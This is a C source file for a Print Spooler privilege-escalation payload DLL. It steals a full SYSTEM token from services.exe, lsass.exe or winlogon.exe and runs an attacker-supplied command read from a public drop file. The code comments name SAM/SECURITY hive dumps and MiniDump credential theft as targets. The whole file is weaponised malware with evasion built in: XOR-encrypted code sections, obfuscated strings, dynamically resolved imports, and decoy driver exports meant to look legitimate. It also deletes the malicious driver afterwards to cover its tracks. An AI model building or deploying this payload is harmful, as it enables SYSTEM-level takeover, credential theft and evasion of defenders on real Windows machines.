/* SpoolKit payload DLL — hardened edition.
 *
 * Loaded by the Print Spooler (as SYSTEM). The spooler runs with a REDUCED
 * SYSTEM token (no SeBackup/SeDebug/SeRestore/etc. — only SeTcbPrivilege).
 * We leverage SeTcbPrivilege to duplicate a FULL SYSTEM token from
 * services.exe/lsass.exe/winlogon.exe, then run the command (read from a drop
 * file) under that full token, synchronously, so DllMain returns only after
 * the command has finished (the SpoolFool copy-files loader frees this DLL
 * as soon as DllMain returns — the work must complete inline).
 *
 * Build flavors (selected by payload_build.py with -D flags):
 *   PAYSEC_ENCRYPTED  payload lives in the .dat2 section, XOR-encrypted on
 *                     disk with a xorshift32 stream; the plaintext .text stub
 *                     decrypts it in place at load (code keeps its linked
 *                     addresses). Without this flag the payload compiles into
 *                     plain .text (no packing signals).
 *   PAYSEC_EXPORTS    add benign driver-style exports + version/manifest
 *                     resources so the PE looks like a normal driver DLL.
 *   PAYSEC_PADSTR     embed a driver-like plaintext string table (padding /
 *                     legitimacy).
 *
 * The import table contains ONLY kernel32!LoadLibraryA / GetProcAddress
 * (VirtualProtect only in the encrypted flavor): every other API is resolved
 * at runtime through GetProcAddress, and every string literal in this file is
 * XOR-encoded by the build transform (SDEC) and decoded at runtime. Nothing
 * payload-specific appears in plaintext on disk.
 *
 * Build: gcc -shared -nostdlib -fno-builtin -mno-stack-arg-probe -Os -s
 *        -o payload.dll payload.obf.c [-DPAYSEC_ENCRYPTED ...] [version.o]
 *        -lkernel32 -lgcc -Wl,-e,DllMain
 */
#include <windows.h>
#include <tlhelp32.h>

/* Section attribute for the payload code. Overridable with -DPAYSEC= (empty)
 * to compile everything into .text instead of the encrypted .dat2 section. */
#ifndef PAYSEC
#define PAYSEC __attribute__((section(".dat2"), used, noinline))
#endif

/* ------------------------------------------------------------------ */
/* Stub (.text, plaintext): entry point + in-place self-decryption     */
/* ------------------------------------------------------------------ */

#if defined(PAYSEC_ENCRYPTED)

static unsigned int rng_state = 0x5EEDC0DEu;

/* xorshift32 — mirrors payload_build.encrypt_section() exactly. */
static unsigned char nextkey(void)
{
    unsigned int x = rng_state;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    rng_state = x;
    return (unsigned char)(x & 0xFFu);
}

/* Locate the encrypted section and decrypt it in place. No string literals
 * here: the section name is compared byte-by-byte. */
static int DecryptSection(HMODULE mod)
{
    static const unsigned char want[8] = { '.', 'd', 'a', 't', '2', 0, 0, 0 };
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS *nt;
    IMAGE_SECTION_HEADER *sec;
    unsigned int i, j;
    DWORD old;

    dos = (IMAGE_DOS_HEADER *)mod;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return 0;
    nt = (IMAGE_NT_HEADERS *)((unsigned char *)mod + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return 0;

    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++)
    {
        int same = 1;
        for (j = 0; j < 8; j++)
            if (sec->Name[j] != want[j]) { same = 0; break; }
        if (!same)
            continue;

        {
            unsigned char *base = (unsigned char *)mod + sec->VirtualAddress;
            DWORD size = sec->SizeOfRawData;
            if (size == 0)
                return 0;
            if (!VirtualProtect(base, size, PAGE_EXECUTE_READWRITE, &old))
                return 0;
            rng_state = 0x5EEDC0DEu;      /* deterministic stream restart */
            for (j = 0; j < size; j++)
                base[j] ^= nextkey();
            VirtualProtect(base, size, PAGE_EXECUTE_READ, &old);
            return 1;
        }
    }
    return 0;
}

#endif /* PAYSEC_ENCRYPTED */

/* Real payload entry — defined in the payload section. */
void PayloadMain(void);

#if defined(PAYSEC_EXPORTS)
/* Benign driver-style exports so the PE looks like a normal driver DLL.
 * They are never called by the spooler on the classic/GDL vectors; they
 * return failure codes so an accidental call is graceful. */
__declspec(dllexport) BOOL WINAPI DrvQueryDriverInfo(DWORD dwMode, PVOID pBuffer, DWORD cbBuf, PDWORD pcbNeeded)
{
    (void)dwMode; (void)pBuffer; (void)cbBuf;
    if (pcbNeeded) *pcbNeeded = 0;
    return FALSE;
}
__declspec(dllexport) BOOL WINAPI DrvDeviceCapabilities(HANDLE hPrinter, PVOID pDeviceName, WORD Capability, PVOID pOutput, PVOID pDevMode)
{
    (void)hPrinter; (void)pDeviceName; (void)Capability; (void)pOutput; (void)pDevMode;
    return FALSE;
}
__declspec(dllexport) BOOL WINAPI DrvConvertDevMode(PVOID pPrinterName, PVOID pdmIn, PVOID pdmOut, PLONG pcbNeeded, DWORD fMode)
{
    (void)pPrinterName; (void)pdmIn; (void)pdmOut; (void)pcbNeeded; (void)fMode;
    return FALSE;
}
__declspec(dllexport) int WINAPI GetDriverInfo(void)
{
    return 1;
}
#endif /* PAYSEC_EXPORTS */

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    (void)hinstDLL;
    (void)lpvReserved;
    if (fdwReason == DLL_PROCESS_ATTACH)
    {
#if defined(PAYSEC_ENCRYPTED)
        if (DecryptSection(hinstDLL))
            PayloadMain();
#else
        PayloadMain();
#endif
    }
    return TRUE;
}

/* ------------------------------------------------------------------ */
/* Payload (encrypted .dat2 section, or plain .text in the plain       */
/* flavors)                                                            */
/* ------------------------------------------------------------------ */

/* Rotating decode buffers for the SDEC string transform. */
static char sbuf[8][512];

/* Decode an XOR-encoded string into its slot buffer. Inserted by the
 * build-time transform; slots rotate so several decodes can coexist in one
 * expression. */
static char *PAYSEC SDEC(int slot, unsigned char key, int n, const unsigned char *e)
{
    char *o = sbuf[slot];
    int i;
    for (i = 0; i < n; i++)
        o[i] = (char)(e[i] ^ key);
    o[n] = 0;
    return o;
}

/* ------------------------------------------------------------------ */
/* Runtime API resolution (dynamic imports)                            */
/* ------------------------------------------------------------------ */

typedef struct
{
    HANDLE (WINAPI *CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    BOOL   (WINAPI *ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    BOOL   (WINAPI *CloseHandle)(HANDLE);
    BOOL   (WINAPI *CreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    BOOL   (WINAPI *CreateProcessAsUserA)(HANDLE, LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    DWORD  (WINAPI *WaitForSingleObject)(HANDLE, DWORD);
    HANDLE (WINAPI *OpenProcess)(DWORD, BOOL, DWORD);
    HANDLE (WINAPI *CreateToolhelp32Snapshot)(DWORD, DWORD);
    BOOL   (WINAPI *Process32First)(HANDLE, LPPROCESSENTRY32);
    BOOL   (WINAPI *Process32Next)(HANDLE, LPPROCESSENTRY32);
    BOOL   (WINAPI *OpenProcessToken)(HANDLE, DWORD, PHANDLE);
    BOOL   (WINAPI *DuplicateTokenEx)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
} API;

static API g;

static void *PAYSEC getapi(const char *mod, const char *name)
{
    HMODULE m = LoadLibraryA(mod);
    if (!m)
        return NULL;
    return (void *)GetProcAddress(m, name);
}

static void PAYSEC LoadApis(void)
{
    g.CreateFileA             = getapi("kernel32.dll", "CreateFileA");
    g.ReadFile                = getapi("kernel32.dll", "ReadFile");
    g.CloseHandle             = getapi("kernel32.dll", "CloseHandle");
    g.CreateProcessA          = getapi("kernel32.dll", "CreateProcessA");
    g.CreateProcessAsUserA    = getapi("kernel32.dll", "CreateProcessAsUserA");
    g.WaitForSingleObject     = getapi("kernel32.dll", "WaitForSingleObject");
    g.OpenProcess             = getapi("kernel32.dll", "OpenProcess");
    g.CreateToolhelp32Snapshot = getapi("kernel32.dll", "CreateToolhelp32Snapshot");
    g.Process32First          = getapi("kernel32.dll", "Process32First");
    g.Process32Next           = getapi("kernel32.dll", "Process32Next");
    g.OpenProcessToken        = getapi("advapi32.dll", "OpenProcessToken");
    g.DuplicateTokenEx        = getapi("advapi32.dll", "DuplicateTokenEx");
}

/* ------------------------------------------------------------------ */
/* Tiny no-CRT helpers (build is -nostdlib)                            */
/* ------------------------------------------------------------------ */

/* Case-insensitive compare (replaces _stricmp). */
static int PAYSEC ieq(const char *a, const char *b)
{
    for (;;)
    {
        unsigned char ca = (unsigned char)*a++;
        unsigned char cb = (unsigned char)*b++;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return 0;
        if (ca == 0) return 1;
    }
}

/* pre + mid + post with a capacity cap (replaces _snprintf). */
static void PAYSEC bld(char *out, size_t cap, const char *pre, const char *mid, const char *post)
{
    size_t o = 0;
    const char *s;
    for (s = pre; *s && o + 1 < cap; s++) out[o++] = *s;
    for (s = mid; *s && o + 1 < cap; s++) out[o++] = *s;
    for (s = post; *s && o + 1 < cap; s++) out[o++] = *s;
    out[o] = 0;
}

/* ------------------------------------------------------------------ */
/* Payload logic                                                       */
/* ------------------------------------------------------------------ */

static DWORD PAYSEC FindSystemPid(const char *name)
{
    DWORD pid = 0;
    PROCESSENTRY32 pe;
    int i;
    HANDLE snap = g.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    for (i = 0; i < (int)sizeof(pe); i++)
        ((unsigned char *)&pe)[i] = 0;
    pe.dwSize = sizeof(pe);

    if (g.Process32First(snap, &pe))
    {
        do {
            if (ieq(pe.szExeFile, name)) { pid = pe.th32ProcessID; break; }
        } while (g.Process32Next(snap, &pe));
    }
    g.CloseHandle(snap);
    return pid;
}

/* Duplicate a full-SYSTEM primary token (SeBackupPrivilege etc. present). */
static HANDLE PAYSEC GetFullSystemToken(void)
{
    const char *cand[4];
    int i;

    cand[0] = "services.exe";
    cand[1] = "lsass.exe";
    cand[2] = "winlogon.exe";
    cand[3] = "csrss.exe";

    for (i = 0; i < 4; i++)
    {
        DWORD pid = FindSystemPid(cand[i]);
        HANDLE hProc, hTok, hDup;
        if (!pid)
            continue;
        hProc = g.OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!hProc)
            continue;
        if (g.OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hTok))
        {
            if (g.DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &hDup))
            {
                g.CloseHandle(hTok);
                g.CloseHandle(hProc);
                return hDup;
            }
            g.CloseHandle(hTok);
        }
        g.CloseHandle(hProc);
    }
    return NULL;
}

/* Spawn a detached SYSTEM process (fallback: current token). */
static void PAYSEC SpawnDetached(const char *cmdline)
{
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    HANDLE tok;
    int i;

    for (i = 0; i < (int)sizeof(si); i++) ((unsigned char *)&si)[i] = 0;
    si.cb = sizeof(si);
    for (i = 0; i < (int)sizeof(pi); i++) ((unsigned char *)&pi)[i] = 0;

    tok = GetFullSystemToken();
    if (tok)
    {
        g.CreateProcessAsUserA(tok, NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
                               CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        g.CloseHandle(tok);
    }
    else
    {
        g.CreateProcessA(NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
                         CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    }
    g.CloseHandle(pi.hProcess);
    g.CloseHandle(pi.hThread);
}

/* Delete the driver this DLL was loaded as (read from ~m.drvname). Runs as a
 * detached SYSTEM helper after a short delay, so a non-admin caller (who
 * cannot DeletePrinterDriverEx themselves) leaves no driver registration
 * behind, and so this DLL can be unloaded safely after the helper fires. */
static void PAYSEC CleanupDriver(void)
{
    char name[256];
    char del[900];
    HANDLE dn;
    DWORD n = 0;
    int i;

    for (i = 0; i < 256; i++) name[i] = 0;
    for (i = 0; i < 900; i++) del[i] = 0;

    dn = g.CreateFileA("C:\\Users\\Public\\~m.drvname", GENERIC_READ, FILE_SHARE_READ, NULL,
                       OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (dn == INVALID_HANDLE_VALUE)
        return;
    g.ReadFile(dn, name, 255, &n, NULL);
    g.CloseHandle(dn);
    if (n == 0)
        return;
    while (n > 0 && (name[n - 1] == '\r' || name[n - 1] == '\n'))
        name[--n] = 0;
    if (n == 0)
        return;

    bld(del, sizeof(del),
        "cmd.exe /c \"timeout /t 2 /nobreak >nul & rundll32 printui.dll,PrintUIEntry /dd /m ",
        name, " /q\"");
    SpawnDetached(del);
}

static DWORD WINAPI PAYSEC RunCommand(LPVOID lpParam)
{
    (void)lpParam;
    {
        static char cmd[2048];
        static char full[2800];
        HANDLE hFile = g.CreateFileA("C:\\Users\\Public\\~m.tmp", GENERIC_READ, FILE_SHARE_READ, NULL,
                                     OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE)
        {
            DWORD nRead = 0;
            g.ReadFile(hFile, cmd, sizeof(cmd) - 1, &nRead, NULL);
            g.CloseHandle(hFile);
            if (nRead > 0)
            {
                while (nRead > 0 && (cmd[nRead - 1] == '\r' || cmd[nRead - 1] == '\n'))
                    cmd[--nRead] = 0;
                if (nRead > 0)
                {
                    STARTUPINFOA si;
                    PROCESS_INFORMATION pi;
                    HANDLE fullTok;
                    BOOL ok = FALSE;
                    int i;

                    for (i = 0; i < (int)sizeof(si); i++) ((unsigned char *)&si)[i] = 0;
                    si.cb = sizeof(si);
                    for (i = 0; i < (int)sizeof(pi); i++) ((unsigned char *)&pi)[i] = 0;

                    bld(full, sizeof(full),
                        "cmd.exe /c \"", cmd, "\" > C:\\Users\\Public\\~m.log 2>&1");

                    /* Prefer a full-SYSTEM token so privilege-gated commands
                     * (reg save SAM/SECURITY, MiniDump, ...) succeed. */
                    fullTok = GetFullSystemToken();
                    if (fullTok != NULL)
                    {
                        ok = g.CreateProcessAsUserA(fullTok, NULL, full, NULL, NULL, FALSE,
                                                    CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
                        g.CloseHandle(fullTok);
                    }
                    if (!ok)
                        ok = g.CreateProcessA(NULL, full, NULL, NULL, FALSE,
                                              CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

                    if (ok)
                    {
                        /* spawn marker: written as soon as the process is up */
                        {
                            HANDLE d = g.CreateFileA("C:\\Users\\Public\\~m.done", GENERIC_WRITE, 0, NULL,
                                                     CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                            if (d != INVALID_HANDLE_VALUE)
                                g.CloseHandle(d);
                        }

                        /* detached mode (~m.detach present): leave the child
                         * running and return so the spooler can unload this
                         * DLL safely. */
                        {
                            HANDLE det = g.CreateFileA("C:\\Users\\Public\\~m.detach", GENERIC_READ, 0, NULL,
                                                       OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                            if (det != INVALID_HANDLE_VALUE)
                            {
                                g.CloseHandle(det);
                                g.CloseHandle(pi.hProcess);
                                g.CloseHandle(pi.hThread);
                                CleanupDriver();
                                return 0;
                            }
                        }

                        g.WaitForSingleObject(pi.hProcess, INFINITE);
                        g.CloseHandle(pi.hProcess);
                        g.CloseHandle(pi.hThread);

                        CleanupDriver();

                        /* completion marker */
                        {
                            HANDLE f = g.CreateFileA("C:\\Users\\Public\\~m.fin", GENERIC_WRITE, 0, NULL,
                                                     CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                            if (f != INVALID_HANDLE_VALUE)
                                g.CloseHandle(f);
                        }
                    }
                }
            }
        }
    }
    return 0;
}

void PAYSEC PayloadMain(void)
{
    LoadApis();
    RunCommand(NULL);
}
